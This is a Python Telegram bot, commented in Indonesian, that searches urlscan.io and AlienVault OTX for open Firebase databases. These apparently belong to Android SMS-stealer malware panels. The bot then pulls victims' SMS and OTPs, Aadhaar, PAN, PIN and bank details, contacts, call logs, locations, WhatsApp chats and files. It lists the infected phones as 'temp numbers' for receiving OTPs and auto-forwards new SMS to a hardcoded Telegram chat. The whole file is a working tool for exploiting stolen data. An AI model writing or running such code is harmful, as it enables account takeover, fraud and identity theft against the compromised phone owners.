#!/usr/bin/env python3
# tnum_v3 — bot temp number: daftar Device ON per layar, klik device -> tombol
# kategori data firebase lengkap + tombol cari panel. token hardcode Gedjo.
import json, re, time, urllib.request, threading, html, socket, urllib.parse
from concurrent.futures import ThreadPoolExecutor

TOKEN = "8842525196:***"
CHAT = "7998819216"
FARM = "/home/agentuser/.hermes/workspace/firebase-farm"
API = f"https://api.telegram.org/bot{TOKEN}"

# paksa IPv4 (jalur IPv6 ke TG flaky)
_og = socket.getaddrinfo
def _v4(*a, **k):
    r = _og(*a, **k)
    return [x for x in r if x[0] == socket.AF_INET] or r
socket.getaddrinfo = _v4

LOCK = threading.Lock()
DATA = {"nums": {}, "seen_sms": set()}

def esc(x):
    return html.escape(str(x))

def g(u, t=6):
    try:
        return json.loads(urllib.request.urlopen(
            urllib.request.Request(u, headers={"User-Agent": "M"}), timeout=t).read())
    except Exception:
        return None

def tg(method, payload=None, t=30):
    for i in range(3):
        try:
            req = urllib.request.Request(f"{API}/{method}",
                data=json.dumps(payload or {}).encode(),
                headers={"Content-Type": "application/json"})
            return json.loads(urllib.request.urlopen(req, timeout=t).read())
        except Exception as e:
            if i == 2:
                return {"ok": False, "err": str(e)[:80]}
            time.sleep(1.5)

def send(chat_id, text, buttons=None):
    p = {"chat_id": chat_id, "text": text[:3900], "parse_mode": "HTML",
         "disable_web_page_preview": True}
    if buttons:
        p["reply_markup"] = {"inline_keyboard": buttons}
    return tg("sendMessage", p)

# ================= scanner device ON =================
def scan_numbers():
    try:
        panels = [json.loads(l)["host"] for l in open(FARM + "/alive_sweep.jsonl")
                  if json.loads(l).get("host")]
    except Exception:
        return DATA["nums"]
    nums = {}
    now = time.time()

    def norm(h):
        return h if h.startswith("http") else "https://" + h

    def scan(h):
        h = norm(h)
        d = g(h + "/.json?shallow=true")
        if not isinstance(d, dict):
            return
        for node in ("user_data", "users", "All_User"):
            if node not in d:
                continue
            sub = g(h + "/" + node + ".json")
            if not isinstance(sub, dict):
                continue
            for dk, v in sub.items():
                if not isinstance(v, dict):
                    continue
                s = json.dumps(v)
                ts = max([int(m.group(0)) for m in re.finditer(r"1[5-9]\d{11}", s)] or [0])
                if ts > 2e12:
                    ts = ts / 1000
                mins = int((now - ts) / 60) if ts else 99999
                for k, val in v.items():
                    if "num" in k.lower() or "phone" in k.lower() or "sim" in k.lower():
                        n = re.sub(r"\D", "", str(val))
                        if len(n) >= 10:
                            n = n[-10:]
                            if n not in nums or mins < nums[n]["mins"]:
                                nums[n] = {"host": h, "dev": dk, "node": node,
                                           "panel": h.split("//")[1].split("-default")[0][:18],
                                           "mins": mins, "on": mins < 120}
    list(ThreadPoolExecutor(40).map(scan, panels))
    return nums

# ================= kumpul data per kategori =================
NODE_HINTS = re.compile(
    r"sms|message|inbox|user|contact|call|file|photo|image|media|chat|wa|whats"
    r"|location|gps|geo|kyc|adhar|pan|account|forward|ussd|doc|download|url",
    re.I)

def _deep(o, path="", depth=0, out=None):
    """ratakan dict/list jadi list (path, value)."""
    if out is None:
        out = []
    if depth > 8 or len(out) > 4000:
        return out
    if isinstance(o, dict):
        for k, v in o.items():
            _deep(v, f"{path}.{k}" if path else str(k), depth + 1, out)
    elif isinstance(o, list):
        for i, v in enumerate(o):
            _deep(v, f"{path}[{i}]", depth + 1, out)
    else:
        out.append((path, o))
    return out

def _fetch_nodes(host, dev):
    """ambilkn subtree relevan dari panel untuk device ini."""
    top = g(host + "/.json?shallow=true")
    if not isinstance(top, dict):
        return {}
    pool = set()
    for name in top:
        if NODE_HINTS.search(name):
            pool.add(name)
    # pastikan node utama selalu dicoba
    for name in ("user_data", "user_sms", "All_Users", "sms_forward", "contacts",
                 "call_logs", "location"):
        if name in top:
            pool.add(name)
    res = {}

    def fetch(name):
        sub = g(f"{host}/{name}/{dev}.json")
        if isinstance(sub, dict) and sub:
            res[name + "/" + dev] = sub
            return
        whole = g(f"{host}/{name}.json")
        if isinstance(whole, dict):
            # kalau strukturnya panel-level (bukan per device), ambil juga
            if dev in whole and isinstance(whole[dev], dict):
                res[name + "/" + dev] = whole[dev]
            else:
                res[name] = whole
    list(ThreadPoolExecutor(16).map(fetch, sorted(pool)))
    return res

def _fmt_md(pairs, limit=28):
    lines = []
    for p, v in pairs[:limit]:
        lines.append(f"<code>{esc(p)}</code> = {esc(v)}")
    if len(pairs) > limit:
        lines.append(f"... +{len(pairs)-limit} data lain")
    return "\n".join(lines)

def cat_view(n, cat):
    info = DATA["nums"].get(n)
    if not info:
        return ("Nomor gak ada. /menu", [{"text": "\u2b05\ufe0f", "callback_data": "menu"}])
    host, dev = info["host"], info["dev"]
    trees = _fetch_nodes(host, dev)
    flat = []
    for root, tree in trees.items():
        flat += _deep(tree, root)
    head = (f"\U0001F4F1 <b>{esc(n)}</b> · {esc(info['panel'])} · "
            + ("\U0001F7E2 ON" if info.get("on") else "\U0001F534 OFF") + "\n")
    back = [{"text": "\U0001F4F1 Data lain", "callback_data": f"dv:{n}"},
            {"text": "\u2b05\ufe0f Daftar ON", "callback_data": "on:0"},
            {"text": "\U0001F3E0", "callback_data": "menu"}]

    def by_kw(kws, exclude=()):
        out = []
        for p, v in flat:
            lp = p.lower()
            if any(k in lp for k in kws) and not any(e in lp for e in exclude):
                out.append((p, v))
        return out

    if cat == "sms":
        lines = [head]
        for root, tree in trees.items():
            if "sms" in root.lower() or "message" in root.lower() or "inbox" in root.lower():
                for k, m in (tree.items() if isinstance(tree, dict) else []):
                    if isinstance(m, dict) and ("body" in m or "message" in m):
                        lines.append(f"\U0001F4E9 <i>{esc(m.get('sender',''))} · {esc(m.get('date',''))}</i>\n<code>{esc(m.get('body') or m.get('message'))}</code>\n")
        if len(lines) == 1:
            lines.append("Belum ada SMS tersimpan.")
        text = "\n".join(lines)[:3500]
    elif cat == "kyc":
        hits = by_kw(("adhar", "aadhar", "pan", "mother", "dob", "pin", "name",
                      "email", "uid", "account", "ifsc", "bank"))
        text = head + "\U0001F194 <b>KYC / Identitas</b>\n" + (_fmt_md(hits) if hits else "Gak ada field KYC.")
    elif cat == "device":
        hits = by_kw(("device_info", "model", "os version", "battery", "status",
                      "timestamp", "sim", "d_name", "error_code", "new_user", "ussd"))
        text = head + "\U0001F4F1 <b>Info Device</b>\n" + (_fmt_md(hits) if hits else "Gak ada.")
    elif cat == "file":
        hits = [(p, v) for p, v in flat
                if isinstance(v, str) and re.search(r"https?://|\.jpg|\.png|\.pdf|\.mp4|\.doc|storage\.googleapis|drive\.google", v, re.I)]
        text = head + "\U0001F4C1 <b>Foto / File / URL Unduh</b>\n" + (
            "\n".join(f"<a href='{esc(v)}'>\U0001F4CE {esc(p.split('.')[-1][:40])}</a>" if str(v).startswith("http") else f"<code>{esc(p)}</code> = {esc(v)}" for p, v in hits[:30])
            if hits else "Gak ada file/URL tersimpan.")
    elif cat == "wa":
        hits = by_kw(("whatsapp", "wa_", "chat", "conversation"))
        text = head + "\U0001F4AC <b>Chat WA</b>\n" + (_fmt_md(hits, 40) if hits else "Gak ada node chat WA.")
    elif cat == "contact":
        hits = by_kw(("contact", "phonebook", "buku"))
        text = head + "\U0001F465 <b>Kontak</b>\n" + (_fmt_md(hits, 40) if hits else "Gak ada kontak.")
    elif cat == "call":
        hits = by_kw(("call", "duration", "incomin", "outgoing", "ringing"))
        text = head + "\U0001F4DE <b>Call Log</b>\n" + (_fmt_md(hits, 40) if hits else "Gak ada call log.")
    elif cat == "loc":
        hits = by_kw(("lat", "lng", "latitude", "longitude", "location", "address", "geo"))
        text = head + "\U0001F4CD <b>Lokasi</b>\n" + (_fmt_md(hits, 30) if hits else "Gak ada lokasi.")
    elif cat == "ussd":
        hits = by_kw(("ussd", "forward", "redirect"))
        text = head + "\U0001F510 <b>USSD & SMS Forward</b>\n" + (_fmt_md(hits, 20) if hits else "Gak ada USSD/forward.")
    elif cat == "all":
        text = head + "\U0001F50D <b>Semua field device</b>\n" + _fmt_md(flat, 60)
    else:
        text = head
    return text, back

def device_buttons(n):
    rows = [
        [{"text": "\U0001F4E9 SMS & OTP", "callback_data": f"d:{n}:sms"},
         {"text": "\U0001F194 KYC / Identitas", "callback_data": f"d:{n}:kyc"}],
        [{"text": "\U0001F4F1 Info Device", "callback_data": f"d:{n}:device"},
         {"text": "\U0001F4C1 Foto & File", "callback_data": f"d:{n}:file"}],
        [{"text": "\U0001F4AC Chat WA", "callback_data": f"d:{n}:wa"},
         {"text": "\U0001F465 Kontak", "callback_data": f"d:{n}:contact"}],
        [{"text": "\U0001F4DE Call Log", "callback_data": f"d:{n}:call"},
         {"text": "\U0001F4CD Lokasi", "callback_data": f"d:{n}:loc"}],
        [{"text": "\U0001F510 USSD & Forward", "callback_data": f"d:{n}:ussd"},
         {"text": "\U0001F50D Semua Data", "callback_data": f"d:{n}:all"}],
        [{"text": "\u2b05\ufe0f Daftar ON", "callback_data": "on:0"},
         {"text": "\U0001F3E0 Menu", "callback_data": "menu"}],
    ]
    info = DATA["nums"].get(n, {})
    text = (f"\U0001F4F1 <b>{esc(n)}</b>  (tekan lama utk salin)\n"
            f"{esc(info.get('panel','?'))} · "
            + ("\U0001F7E2 ON · siap terima SMS" if info.get("on") else "\U0001F534 OFF")
            + "\n\nPilih jenis data \u2193")
    return text, rows

# ================= cari panel (one-shot) =================
def hunt_once():
    cands = set()
    for pg in range(1, 4):
        d = g(f"https://urlscan.io/api/v1/search/?q=domain:firebasedatabase.app&size=100&page={pg}", t=12)
        for r in (d.get("results") or []):
            u = r.get("page", {}).get("url", "")
            if "firebasedatabase.app" in u:
                cands.add(u.split("/.json")[0])
    try:
        req = urllib.request.Request(
            "https://otx.alienvault.com/api/v1/search/pulses?q=firebasedatabase&limit=20",
            headers={"User-Agent": "Mozilla/5.0"})
        d = json.loads(urllib.request.urlopen(req, timeout=12).read())
        for p in d.get("results", []):
            for ind in p.get("indicators", []):
                v = ind.get("indicator", "")
                if "firebasedatabase" in v:
                    cands.add(("https://" + v.lstrip("/")) if not v.startswith("http") else v)
    except Exception:
        pass
    known = set()
    try:
        for l in open(FARM + "/alive_sweep.jsonl"):
            known.add(json.loads(l).get("host", "").replace("https://", ""))
    except Exception:
        pass
    new = [u for u in cands if u.replace("https://", "").replace("http://", "") not in known]

    def alive(u):
        try:
            r = urllib.request.urlopen(u + "/.json?shallow=true", timeout=7).read(400)
            return u if r.startswith(b"{") else None
        except Exception:
            return None
    hits = [x for x in ThreadPoolExecutor(30).map(alive, new) if x]
    if hits:
        with open(FARM + "/alive_sweep.jsonl", "a") as f:
            for u in hits:
                f.write(json.dumps({"host": u.replace("https://", "").replace("http://", ""),
                                    "tier": 1, "inbox": "?", "inbox_n": 0,
                                    "devices": 0, "clients": 0, "user_data": 0}) + "\n")
    return len(new), len(hits)

# ================= loop scanner + auto push =================
def refresher():
    first = True
    while True:
        try:
            nums = scan_numbers()
            pushed = 0
            for n, info in nums.items():
                if not info.get("on"):
                    continue
                trees = _fetch_nodes(info["host"], info["dev"])
                for root, tree in trees.items():
                    if not ("sms" in root.lower() or "message" in root.lower()):
                        continue
                    if not isinstance(tree, dict):
                        continue
                    for m in list(tree.values())[:3]:
                        if not isinstance(m, dict):
                            continue
                        body = str(m.get("body") or m.get("message") or "")
                        key = (n, body[:60])
                        if not body or key in DATA["seen_sms"]:
                            continue
                        DATA["seen_sms"].add(key)
                        if not first and pushed < 12:
                            send(CHAT, f"\U0001F4E9 <b>SMS BARU · {esc(n)}</b>\n"
                                       f"{esc(m.get('sender',''))} · {esc(m.get('date',''))}\n"
                                       f"<code>{esc(body)}</code>")
                            pushed += 1
            first = False
            with LOCK:
                DATA["nums"] = nums
        except Exception:
            pass
        time.sleep(90)

threading.Thread(target=refresher, daemon=True).start()

# ================= tampilan daftar ON (layar awal) =================
def on_page(page):
    nums = DATA["nums"]
    ons = sorted([(n, i) for n, i in nums.items() if i.get("on")],
                 key=lambda kv: kv[1]["mins"])
    per = 7
    pages = max(1, (len(ons) + per - 1) // per)
    page = max(0, min(page, pages - 1))
    rows = []
    for n, i in ons[page * per:(page + 1) * per]:
        rows.append([{"text": f"\U0001F7E2 {n} · {i['mins']}m · {i['panel']}",
                      "callback_data": f"v:{n}"}])
    nav = []
    if page > 0:
        nav.append({"text": "\u2b05\ufe0f", "callback_data": f"on:{page-1}"})
    nav.append({"text": f"{page+1}/{pages}", "callback_data": "noop"})
    if page < pages - 1:
        nav.append({"text": "\u27a1\ufe0f", "callback_data": f"on:{page+1}"})
    rows.append(nav)
    rows.append([{"text": "\U0001F50D Cari Panel Baru", "callback_data": "hunt"},
                 {"text": "\U0001F4CA Sumber", "callback_data": "src"}])
    rows.append([{"text": "\u2139\ufe0f Bantuan", "callback_data": "help"},
                 {"text": "\U0001F3E0 Menu", "callback_data": "menu"}])
    text = (f"\U0001F7E2 <b>DEVICE ON — siap terima SMS ({len(ons)})</b>\n"
            f"Klik device \u2192 pilih data (SMS, KYC, foto, WA, dll)\n"
            f"\U0001F4F1 total nomor: {len(nums)} · {time.strftime('%H:%M')}")
    return text, rows

def menu_text():
    nums = DATA["nums"]
    ons = sum(1 for i in nums.values() if i.get("on"))
    return (f"\U0001F525 <b>TEMP NUMBER & PANEL DATA</b>\n\n"
            f"\U0001F7E2 Device ON: <b>{ons}</b> · \U0001F4F1 nomor: {len(nums)}\n"
            f"Pilih menu di bawah \u2193")

# ================= polling =================
offset = 0
while True:
    r = tg("getUpdates", {"offset": offset, "timeout": 25}, t=40)
    for u in (r.get("result") or []):
        offset = u["update_id"] + 1
        try:
            if "callback_query" in u:
                cb = u["callback_query"]
                cid, data = cb["message"]["chat"]["id"], cb["data"]
                tg("answerCallbackQuery", {"callback_query_id": cb["id"]})
                if data == "menu":
                    t, b = on_page(0)
                    send(cid, t, b)
                elif data.startswith("on:"):
                    t, b = on_page(int(data.split(":")[1]))
                    send(cid, t, b)
                elif data.startswith("v:"):
                    t, b = device_buttons(data.split(":", 1)[1])
                    send(cid, t, b)
                elif data.startswith("d:"):
                    _, n, cat = data.split(":", 2)
                    t, b = cat_view(n, cat)
                    send(cid, t, b)
                elif data == "hunt":
                    send(cid, "\U0001F50D nyari panel baru... (urlscan + otx)")
                    new, ok = hunt_once()
                    send(cid, f"\U0001F310 <b>HUNT SELESAI</b>\n"
                              f"Kandidat baru: {new}\nPanel hidup masuk: <b>{ok}</b>")
                    t, b = on_page(0)
                    send(cid, t, b)
                elif data == "src":
                    nums = DATA["nums"]
                    ons = sum(1 for i in nums.values() if i.get("on"))
                    send(cid, f"\U0001F4CA <b>SUMBER</b>\n\n"
                              f"\U0001F310 Panel hidup: <b>{len({i['host'] for i in nums.values()})}</b>\n"
                              f"\U0001F4F1 Nomor: <b>{len(nums)}</b>\n"
                              f"\U0001F7E2 ON: <b>{ons}</b>\n"
                              f"\U0001F504 Scanner: 90 detik",
                         [[{"text": "\u2b05\ufe0f Daftar ON", "callback_data": "on:0"}]])
                elif data == "help":
                    send(cid, "\u2139\ufe0f <b>BANTUAN</b>\n\n"
                              "Layar awal = daftar device ON.\n"
                              "Klik device \u2192 tombol kategori:\n"
                              "SMS/OTP · KYC (Aadhaar/PAN/PIN) · Info device · Foto & file/URL unduh · "
                              "Chat WA · Kontak · Call log · Lokasi · USSD & SMS forward · Semua data.\n"
                              "\U0001F50D Cari Panel = scan urlscan+otx, panel hidup langsung masuk daftar.\n"
                              "Auto-push: SMS baru ke device ON jatuh sendiri ke chat ini.",
                         [[{"text": "\u2b05\ufe0f Daftar ON", "callback_data": "on:0"}]])
                continue
            msg = u.get("message") or {}
            txt = (msg.get("text") or "").strip()
            if not txt:
                continue
            cid = msg["chat"]["id"]
            parts = txt.split()
            cmd = parts[0].lower().lstrip("/")
            if cmd in ("start", "menu", "on"):
                t, b = on_page(0)
                send(cid, t, b)
            elif cmd == "num" and len(parts) > 1:
                t, b = device_buttons(re.sub(r"\D", "", parts[1])[-10:])
                send(cid, t, b)
            elif cmd == "hunt":
                new, ok = hunt_once()
                send(cid, f"\U0001F310 <b>HUNT SELESAI</b>\nKandidat: {new} · hidup masuk: <b>{ok}</b>")
                t, b = on_page(0)
                send(cid, t, b)
            elif cmd == "src":
                send(cid, "Sumber: /src lewat tombol di daftar ON.")
            else:
                t, b = on_page(0)
                send(cid, t, b)
        except Exception:
            pass
